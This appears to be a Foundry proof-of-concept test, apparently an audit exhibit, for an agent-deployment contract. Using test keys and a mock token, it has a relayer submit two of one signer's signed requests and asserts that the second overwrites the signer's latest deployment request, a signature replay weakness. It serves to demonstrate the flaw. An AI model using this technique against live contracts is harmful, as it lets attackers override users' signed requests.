// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L04_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        bytes32 pid = keccak256("l04-project");
        string memory prop = "base64Proposal";
        string memory url1 = "https://a.example";
        string memory url2 = "https://b.example";

        bytes memory sig1 = _sign(pk, pid, prop, url1);
        bytes memory sig2 = _sign(pk, pid, prop, url2);

        vm.startPrank(relayer);
        bytes32 req1 = blueprint.createAgentWithTokenWithSig(pid, prop, address(0), url1, address(mockToken), sig1);
        (bool ok2, bytes memory ret2) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
                pid, prop, address(0), url2, address(mockToken), sig2
            )
        );
        vm.stopPrank();

        assertTrue(req1 != bytes32(0), "req1 zero");
        assertTrue(ok2, "second call reverted: no overwrite");
        bytes32 req2 = abi.decode(ret2, (bytes32));
        assertTrue(req2 != bytes32(0), "req2 zero");
        assertEq(blueprint.getLatestDeploymentRequestID(signer), req2, "latest not req2");
    }

    function _sign(uint256 pk, bytes32 pid, string memory prop, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
